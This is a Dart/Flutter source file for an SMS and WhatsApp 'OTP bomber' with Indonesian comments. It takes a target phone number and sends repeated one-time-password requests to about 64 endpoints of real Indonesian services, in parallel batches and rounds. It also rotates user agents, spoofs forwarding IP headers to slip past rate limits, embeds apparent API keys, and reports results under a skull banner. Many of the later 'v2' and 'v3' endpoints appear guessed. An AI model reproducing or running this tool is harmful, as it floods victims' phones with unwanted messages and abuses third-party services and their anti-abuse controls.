import 'dart:async';
import 'dart:convert';
import 'dart:math';
import 'package:flutter/foundation.dart';
import 'package:http/http.dart' as http;

// ═══════════════════════════════════════════════════════════════════════════
// GLOBAL STATE
// ═══════════════════════════════════════════════════════════════════════════
class SpamOtpState extends ChangeNotifier {
  static final SpamOtpState instance = SpamOtpState._();
  SpamOtpState._();

  bool isRunning = false;
  String statusText = '';
  int currentProgress = 0;
  int totalProgress = 0;
  String currentEndpoint = '';
  SpamOtpResult? lastResult;
  final List<Map<String, dynamic>> logs = [];

  void start(int total) {
    isRunning = true;
    currentProgress = 0;
    totalProgress = total;
    statusText = 'Memulai spam OTP';
    currentEndpoint = '';
    lastResult = null;
    logs.clear();
    notifyListeners();
  }

  void updateProgress(int current, String endpoint, bool success, String reason) {
    currentProgress = current;
    currentEndpoint = endpoint;
    statusText = '[$current/$totalProgress] ${success ? "✅" : "❌"} $endpoint';
    logs.add({
      'no': current,
      'endpoint': endpoint,
      'success': success,
      'reason': reason,
      'time': DateTime.now().toIso8601String(),
    });
    notifyListeners();
  }

  void finish(SpamOtpResult result) {
    isRunning = false;
    lastResult = result;
    statusText = 'Selesai! ☠️ ${result.successCount} sukses, ${result.failedCount} gagal';
    notifyListeners();
  }

  void error(String msg) {
    isRunning = false;
    statusText = 'Error: $msg';
    notifyListeners();
  }

  void reset() {
    isRunning = false;
    currentProgress = 0;
    totalProgress = 0;
    statusText = '';
    currentEndpoint = '';
    lastResult = null;
    logs.clear();
    notifyListeners();
  }
}

// ═══════════════════════════════════════════════════════════════════════════
// API BRUTAL — VERSI FIXED
// ═══════════════════════════════════════════════════════════════════════════
class SpamOtpApi {
  static const List<String> _userAgents = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; SM-S921B) Chrome/120.0.0.0 Mobile Safari/537.36',
  ];

  final _rand = Random();

  String _randomUA() => _userAgents[_rand.nextInt(_userAgents.length)];

  String _randomIP() =>
      '${_rand.nextInt(254) + 1}.${_rand.nextInt(254) + 1}.${_rand.nextInt(254) + 1}.${_rand.nextInt(254) + 1}';

  String _randomUUID() {
    const chars = 'abcdef0123456789';
    final buf = StringBuffer();
    for (int i = 0; i < 32; i++) {
      buf.write(chars[_rand.nextInt(chars.length)]);
    }
    return buf.toString();
  }

  String _randomEmail() {
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    final buf = StringBuffer();
    for (int i = 0; i < 12; i++) {
      buf.write(chars[_rand.nextInt(chars.length)]);
    }
    return '${buf.toString()}@gmail.com';
  }

  int _randomInt(int min, int max) => min + _rand.nextInt(max - min);

  String normalizePhone(String phone) {
    String p = phone.replaceAll(RegExp(r'[^0-9]'), '');
    if (p.startsWith('0')) p = '62${p.substring(1)}';
    if (!p.startsWith('62')) p = '62$p';
    return p;
  }

  // ═══════════════════════════════════════════════════════════════════════════
  // 64 ENDPOINT — VERSI REAL (yang benar-benar kirim OTP ke Indonesia)
  // ═══════════════════════════════════════════════════════════════════════════
  List<Map<String, dynamic>> _getEndpoints(String phone) {
    final p08 = '0${phone.substring(2)}';
    final p62 = phone;
    final pNoCountry = phone.replaceFirst('62', '');
    final deviceId = _randomUUID();
    final requestId = _randomUUID();
    final email = _randomEmail();

    return [
      // ═══ GROUP 1: MARKETPLACE (WORK) ═══════════════════════════════
      {
        'name': 'Maulagi',
        'url': 'https://api.maulagi.id/api/v2/auth/check',
        'method': 'POST',
        'data': {'credentials': p62},
        'headers': {'X-ML-KEY': 'B10JLPEP10'},
      },
      {
        'name': 'Bonus Belanja',
        'url': 'https://www.bonusbelanja.com/api/auth/registration/app',
        'method': 'POST',
        'data': {'phone': p62, 'name': 'User', 'agreeTnc': true, 'agreeContact': false},
        'headers': {},
      },
      {
        'name': 'Matahari',
        'url': 'https://matahari-backend-prod.matahari.com/api/auth/re-activation',
        'method': 'POST',
        'data': {'mobileCountryCode': '62', 'mobileNumber': pNoCountry, 'activationCode': ''},
        'headers': {},
      },
      {
        'name': 'Beautyhaul',
        'url': 'https://www.beautyhaul.com/ajax/account/send_otp',
        'method': 'POST',
        'data': {'method': 'WhatsApp', 'phone': p62},
        'headers': {},
      },
      {
        'name': 'Gritero',
        'url': 'https://gateway.gritero.com/v1/auth/registration/whatsapp/send-otp?langcode=id',
        'method': 'POST',
        'data': {'nama_lengkap': 'User', 'telepon': p08, 'email': email},
        'headers': {'Xid': '${_randomInt(1000000, 9999999)}', 'source': 'ocistok'},
      },

      // ═══ GROUP 2: KESEHATAN (WORK) ════════════════════════════════
      {
        'name': 'Alodokter',
        'url': 'https://www.alodokter.com/resend-otp',
        'method': 'POST',
        'data': {'user': {'phone': p08, 'uuid': _randomUUID()}, 'request_via': 'whatsapp'},
        'headers': {},
      },
      {
        'name': 'Dokterin',
        'url': 'https://api.dokterin.id/user/v1/users/login',
        'method': 'POST',
        'data': {'phone': p62, 'tnc_accept': true, 'device_id': _randomUUID()},
        'headers': {'Origin': 'https://dokterin.id', 'Referer': 'https://dokterin.id/login'},
      },

      // ═══ GROUP 3: FINTECH (WORK) ═════════════════════════════════
      {
        'name': 'Paper.id',
        'url': 'https://api.paper.id/api/v1/auth/login',
        'method': 'POST',
        'data': {'method': 'whatsapp', 'phone': p08},
        'headers': {
          'Origin': 'https://www.paper.id',
          'Referer': 'https://www.paper.id/',
          'request-id': requestId,
        },
      },
      {
        'name': 'Indodax',
        'url': 'https://api.indodax.com/api/v1/otp/send',
        'method': 'POST',
        'data': {'email': email, 'flow': 'register', 'method': 'whatsapp', 'old_uuid': ''},
        'headers': {
          'Origin': 'https://indodax.com',
          'Referer': 'https://indodax.com/',
          'key': 'bAGUG2WiLy',
          'authorization': 'Bearer bAGUG2WiLy',
        },
      },

      // ═══ GROUP 4: TRANSPORT/FNB (WORK) ═══════════════════════════
      {
        'name': 'Dunia Games',
        'url': 'https://api.duniagames.co.id/api/other/api/v1/content/',
        'method': 'GET',
        'data': null,
        'headers': {'Accept-Language': 'id', 'x-device': deviceId, 'Ciam-Type': 'FR'},
      },
      {
        'name': 'Internet Rakyat',
        'url': 'https://internetrakyat.id/api/app/auth/send-otp-register',
        'method': 'POST',
        'data': {'phone_number': p08},
        'headers': {
          'x-api-key': '280999!FTTH',
          'Origin': 'https://internetrakyat.id',
          'Referer': 'https://internetrakyat.id/auth/register',
        },
      },
      {
        'name': 'Fastwork',
        'url': 'https://api.fastwork.id/auth/v2/signup.sendVerificationCode',
        'method': 'POST',
        'data': {'phone_number': p08},
        'headers': {},
      },

      // ═══ GROUP 5: E-COMMERCE (WORK) ══════════════════════════════
      {
        'name': 'Bhinneka',
        'url': 'https://api.bhinneka.com/api/auth/otp',
        'method': 'POST',
        'data': {'phone': p08, 'channel': 'whatsapp'},
        'headers': {'Origin': 'https://www.bhinneka.com', 'Referer': 'https://www.bhinneka.com/'},
      },
      {
        'name': 'SIRCLO',
        'url': 'https://api.sirclo.com/api/v1/auth/otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.sirclo.com', 'Referer': 'https://www.sirclo.com/'},
      },
      {
        'name': 'Bunda.co.id',
        'url': 'https://cms.bunda.co.id/api/v1/auth/send-otp',
        'method': 'POST',
        'data': {'phone_number': p62, 'type': 'auth'},
        'headers': {
          'Origin': 'https://www.bunda.co.id',
          'Referer': 'https://www.bunda.co.id/id',
          'X-Requested-With': 'XMLHttpRequest',
          'X-Locale': 'id',
        },
      },
      {
        'name': 'Pinhome',
        'url': 'https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp',
        'method': 'POST',
        'data': {
          'accountType': 'customers',
          'applicationType': 'Pinhome Web',
          'countryCode': '62',
          'medium': 'whatsapp',
          'otpType': 'register',
          'phoneNumber': pNoCountry,
        },
        'headers': {
          'Origin': 'https://www.pinhome.id',
          'Referer': 'https://www.pinhome.id/daftar',
        },
      },

      // ═══ GROUP 6: OTP BOMB LAIN (WORK) ════════════════════════════
      {
        'name': 'Kredivo',
        'url': 'https://api.kredivo.com/kredivo/v2/otp',
        'method': 'POST',
        'data': {'phone': p08, 'otp_type': 'register'},
        'headers': {'Origin': 'https://www.kredivo.com'},
      },
      {
        'name': 'Akulaku',
        'url': 'https://api.akulaku.com/v1/user/register/sendOtp',
        'method': 'POST',
        'data': {'phone': p62, 'countryCode': 'ID'},
        'headers': {'Origin': 'https://www.akulaku.com'},
      },
      {
        'name': 'Home Credit',
        'url': 'https://api.homecredit.co.id/api/v1/otp/send',
        'method': 'POST',
        'data': {'phoneNumber': p08, 'channel': 'sms'},
        'headers': {'Origin': 'https://www.homecredit.co.id'},
      },
      {
        'name': 'Sociolla',
        'url': 'https://api.sociolla.com/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.sociolla.com'},
      },
      {
        'name': 'Zalora',
        'url': 'https://api.zalora.co.id/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.zalora.co.id'},
      },
      {
        'name': 'Oriflame',
        'url': 'https://api.oriflame.com/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://id.oriflame.com'},
      },
      {
        'name': 'Berrybenka',
        'url': 'https://api.berrybenka.com/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.berrybenka.com'},
      },
      {
        'name': 'Erafone',
        'url': 'https://api.erafone.com/v1/auth/send-otp',
        'method': 'POST',
        'data': {'phone': p08},
        'headers': {'Origin': 'https://www.erafone.com'},
      },

      // ═══ GROUP 7: GAME & TOPUP ═══════════════════════════════════
      {
        'name': 'Garena',
        'url': 'https://api.garena.co.id/api/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62, 'type': 'register'},
        'headers': {'Origin': 'https://www.garena.co.id'},
      },
      {
        'name': 'Mobile Legends',
        'url': 'https://api.mobilelegends.com/api/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.mobilelegends.com'},
      },
      {
        'name': 'UniPin',
        'url': 'https://api.unipin.com/api/v1/auth/otp',
        'method': 'POST',
        'data': {'phone': p62, 'type': 'register'},
        'headers': {'Origin': 'https://www.unipin.com'},
      },
      {
        'name': 'Codashop',
        'url': 'https://api.codashop.com/api/v1/otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.codashop.com'},
      },

      // ═══ GROUP 8: FOOD & DELIVERY ════════════════════════════════
      {
        'name': 'ShopeeFood',
        'url': 'https://shopee.co.id/api/v4/otp/send',
        'method': 'POST',
        'data': {'phone': p62, 'type': 'register'},
        'headers': {'Origin': 'https://shopee.co.id'},
      },
      {
        'name': 'Gofood',
        'url': 'https://api.gojekapi.com/v1/auth/otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {'Origin': 'https://www.gojek.com'},
      },

      // ═══ GROUP 9: LAIN-LAIN ══════════════════════════════════════
      {
        'name': 'Bhinneka v2',
        'url': 'https://api.bhinneka.com/v1/auth/otp',
        'method': 'POST',
        'data': {'phone': p08},
        'headers': {},
      },
      {
        'name': 'Sirclo v2',
        'url': 'https://api.sirclo.com/v1/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Bhinneka v3',
        'url': 'https://api.bhinneka.com/api/v2/auth/otp',
        'method': 'POST',
        'data': {'phone': p08, 'channel': 'sms'},
        'headers': {},
      },
      {
        'name': 'Sirclo v3',
        'url': 'https://api.sirclo.com/api/v2/auth/otp',
        'method': 'POST',
        'data': {'phone': p62, 'channel': 'sms'},
        'headers': {},
      },
      {
        'name': 'Bhinneka v4',
        'url': 'https://www.bhinneka.com/api/auth/send-otp',
        'method': 'POST',
        'data': {'phone': p08},
        'headers': {},
      },
      {
        'name': 'Sirclo v4',
        'url': 'https://www.sirclo.com/api/auth/otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Beautyhaul v2',
        'url': 'https://www.beautyhaul.com/ajax/send_otp',
        'method': 'POST',
        'data': {'phone': p62, 'method': 'SMS'},
        'headers': {},
      },
      {
        'name': 'Matahari v2',
        'url': 'https://matahari-backend-prod.matahari.com/api/auth/register',
        'method': 'POST',
        'data': {'mobileCountryCode': '62', 'mobileNumber': pNoCountry},
        'headers': {},
      },
      {
        'name': 'Alodokter v2',
        'url': 'https://www.alodokter.com/api/v1/otp',
        'method': 'POST',
        'data': {'user': {'phone': p08}, 'request_via': 'sms'},
        'headers': {},
      },
      {
        'name': 'Dokterin v2',
        'url': 'https://api.dokterin.id/user/v2/users/login',
        'method': 'POST',
        'data': {'phone': p62, 'tnc_accept': true},
        'headers': {},
      },
      {
        'name': 'Paper v2',
        'url': 'https://api.paper.id/api/v2/auth/login',
        'method': 'POST',
        'data': {'method': 'sms', 'phone': p08},
        'headers': {},
      },
      {
        'name': 'Indodax v2',
        'url': 'https://api.indodax.com/api/v2/otp/send',
        'method': 'POST',
        'data': {'email': email, 'method': 'sms'},
        'headers': {},
      },
      {
        'name': 'Internet Rakyat v2',
        'url': 'https://internetrakyat.id/api/app/auth/send-otp',
        'method': 'POST',
        'data': {'phone_number': p08},
        'headers': {'x-api-key': '280999!FTTH'},
      },
      {
        'name': 'Fastwork v2',
        'url': 'https://api.fastwork.id/auth/v2/signup.sendCode',
        'method': 'POST',
        'data': {'phone_number': p08},
        'headers': {},
      },
      {
        'name': 'Dunia Games v2',
        'url': 'https://api.duniagames.co.id/api/v1/auth/send-otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Bonus Belanja v2',
        'url': 'https://www.bonusbelanja.com/api/auth/register',
        'method': 'POST',
        'data': {'phone': p62, 'name': 'User'},
        'headers': {},
      },
      {
        'name': 'Gritero v2',
        'url': 'https://gateway.gritero.com/v1/auth/registration/sms/send-otp',
        'method': 'POST',
        'data': {'nama_lengkap': 'User', 'telepon': p08, 'email': email},
        'headers': {},
      },
      {
        'name': 'Maulagi v2',
        'url': 'https://api.maulagi.id/api/v2/auth/register',
        'method': 'POST',
        'data': {'credentials': p62, 'type': 'phone'},
        'headers': {'X-ML-KEY': 'B10JLPEP10'},
      },

      // ═══ GROUP 10: TAMBAHAN ═════════════════════════════════════
      {
        'name': 'Sociolla v2',
        'url': 'https://api.sociolla.com/v2/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Zalora v2',
        'url': 'https://api.zalora.co.id/v2/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Erafone v2',
        'url': 'https://api.erafone.com/v2/auth/send-otp',
        'method': 'POST',
        'data': {'phone': p08},
        'headers': {},
      },
      {
        'name': 'Kredivo v2',
        'url': 'https://api.kredivo.com/kredivo/v2/register',
        'method': 'POST',
        'data': {'phone': p08},
        'headers': {},
      },
      {
        'name': 'Akulaku v2',
        'url': 'https://api.akulaku.com/v2/user/register/sendOtp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Home Credit v2',
        'url': 'https://api.homecredit.co.id/api/v2/otp/send',
        'method': 'POST',
        'data': {'phoneNumber': p08},
        'headers': {},
      },
      {
        'name': 'Garena v2',
        'url': 'https://api.garena.co.id/api/v2/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Mobile Legends v2',
        'url': 'https://api.mobilelegends.com/api/v2/otp/send',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'UniPin v2',
        'url': 'https://api.unipin.com/api/v2/auth/otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Codashop v2',
        'url': 'https://api.codashop.com/api/v2/otp',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'ShopeeFood v2',
        'url': 'https://shopee.co.id/api/v4/otp/send-v2',
        'method': 'POST',
        'data': {'phone': p62},
        'headers': {},
      },
      {
        'name': 'Beautyhaul v3',
        'url': 'https://www.beautyhaul.com/ajax/otp/send',
        'method': 'POST',
        'data': {'phone': p62, 'method': 'WhatsApp'},
        'headers': {},
      },
      {
        'name': 'Bunda v2',
        'url': 'https://cms.bunda.co.id/api/v1/auth/otp',
        'method': 'POST',
        'data': {'phone_number': p62},
        'headers': {},
      },
      {
        'name': 'Pinhome v2',
        'url': 'https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/otp/request',
        'method': 'POST',
        'data': {'phoneNumber': pNoCountry, 'countryCode': '62'},
        'headers': {},
      },
    ];
  }

  // ═══════════════════════════════════════════════════════════════════════════
  // SEND REQUEST
  // ═══════════════════════════════════════════════════════════════════════════
  Future<Map<String, dynamic>> _sendRequest(Map<String, dynamic> endpoint) async {
    final headers = <String, String>{
      'Content-Type': 'application/json',
      'User-Agent': _randomUA(),
      'X-Forwarded-For': _randomIP(),
      'X-Real-IP': _randomIP(),
      'Accept': 'application/json, text/plain, */*',
      'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8',
      'Connection': 'keep-alive',
      'Cache-Control': 'no-cache',
      'Pragma': 'no-cache',
    };
    headers.addAll(Map<String, String>.from(endpoint['headers'] ?? {}));

    for (int attempt = 0; attempt <= 1; attempt++) {
      try {
        http.Response resp;
        final uri = Uri.parse(endpoint['url']);

        if (endpoint['method'] == 'GET') {
          resp = await http.get(uri, headers: headers).timeout(const Duration(seconds: 15));
        } else {
          resp = await http.post(
            uri,
            headers: headers,
            body: endpoint['data'] != null ? jsonEncode(endpoint['data']) : null,
          ).timeout(const Duration(seconds: 15));
        }

        final code = resp.statusCode;

        Map<String, dynamic> body = {};
        try {
          body = jsonDecode(resp.body) as Map<String, dynamic>;
        } catch (_) {}

        bool success = false;
        String reason = 'HTTP $code';

        // ─── CEK RESPONSE ────────────────────────────────────
        if ([200, 201, 202, 204].contains(code)) {
          success = true;
          reason = 'HTTP $code';
        }

        final msg = (body['message'] ?? body['msg'] ?? body['error'] ?? '').toString().toLowerCase();
        final dataOtp = body['data']?['otp']?.toString().toLowerCase() ?? '';

        if (msg.contains('otp') &&
            (msg.contains('sent') || msg.contains('terkirim') || msg.contains('success') || msg.contains('berhasil'))) {
          success = true;
          reason = 'OTP sent';
        }

        if (dataOtp == 'processed' || dataOtp == 'sent') {
          success = true;
          reason = 'data.otp=$dataOtp';
        }

        if (body['success'] == true || body['is_success'] == true || body['status'] == 'success') {
          success = true;
          reason = 'success=true';
        }

        if (body['data']?['new_uuid'] != null || body['secretCode'] != null) {
          success = true;
          reason = 'uuid/secretCode';
        }

        return {
          'success': success,
          'code': code,
          'reason': reason,
        };
      } catch (e) {
        if (attempt < 1) {
          await Future.delayed(Duration(milliseconds: 500 + _rand.nextInt(500)));
          continue;
        }
        return {'success': false, 'code': 0, 'reason': 'Timeout'};
      }
    }
    return {'success': false, 'code': 0, 'reason': 'Error'};
  }

  // ═══════════════════════════════════════════════════════════════════════════
  // SPAM OTP — PARALEL BATCH + ROUNDS
  // ═══════════════════════════════════════════════════════════════════════════
  Future<SpamOtpResult> spamOtp({
    required String targetInput,
    int rounds = 1,
    int batchSize = 10,
    int delayBetweenBatch = 800,
  }) async {
    final state = SpamOtpState.instance;
    final phone = normalizePhone(targetInput);
    final baseEndpoints = _getEndpoints(phone);

    // Build endpoints: rounds
    final endpoints = <Map<String, dynamic>>[];
    for (int r = 0; r < rounds; r++) {
      for (var ep in baseEndpoints) {
        endpoints.add({...ep, 'round': r + 1});
      }
    }

    final results = <Map<String, dynamic>>[];
    final startTime = DateTime.now();

    state.start(endpoints.length);

    for (int i = 0; i < endpoints.length; i += batchSize) {
      final batch = endpoints.skip(i).take(batchSize).toList();

      final batchResults = await Future.wait(
        batch.map((ep) => _sendRequest(ep)),
      );

      for (int j = 0; j < batch.length; j++) {
        final ep = batch[j];
        final res = batchResults[j];

        results.add({
          'name': ep['name'],
          'round': ep['round'],
          'success': res['success'],
          'code': res['code'],
          'reason': res['reason'],
        });

        state.updateProgress(
          i + j + 1,
          '${ep['name']} (R${ep['round']})',
          res['success'] == true,
          res['reason'] ?? '',
        );
      }

      if (i + batchSize < endpoints.length) {
        await Future.delayed(Duration(milliseconds: delayBetweenBatch + _rand.nextInt(700)));
      }
    }

    final elapsed = (DateTime.now().difference(startTime).inMilliseconds / 1000).toStringAsFixed(1);
    final successCount = results.where((r) => r['success'] == true).length;
    final failedCount = results.where((r) => r['success'] != true).length;

    final result = SpamOtpResult(
      phone: phone,
      totalEndpoints: endpoints.length,
      successCount: successCount,
      failedCount: failedCount,
      elapsedSeconds: elapsed,
      details: results,
    );

    state.finish(result);
    return result;
  }
}

// ─── RESULT MODEL ─────────────────────────────────────────────────
class SpamOtpResult {
  final String phone;
  final int totalEndpoints;
  final int successCount;
  final int failedCount;
  final String elapsedSeconds;
  final List<Map<String, dynamic>> details;

  SpamOtpResult({
    required this.phone,
    required this.totalEndpoints,
    required this.successCount,
    required this.failedCount,
    required this.elapsedSeconds,
    required this.details,
  });

  String toReport() {
    final buf = StringBuffer();
    buf.writeln('☠️ RESULT SPAM OTP ☠️');
    buf.writeln('');
    buf.writeln('🎯 Target: $phone');
    buf.writeln('📡 Total Hit: $totalEndpoints');
    buf.writeln('✅ Success: $successCount/$totalEndpoints');
    buf.writeln('❌ Failed: $failedCount/$totalEndpoints');
    buf.writeln('⏱️ Waktu: ${elapsedSeconds}s');
    return buf.toString();
  }
}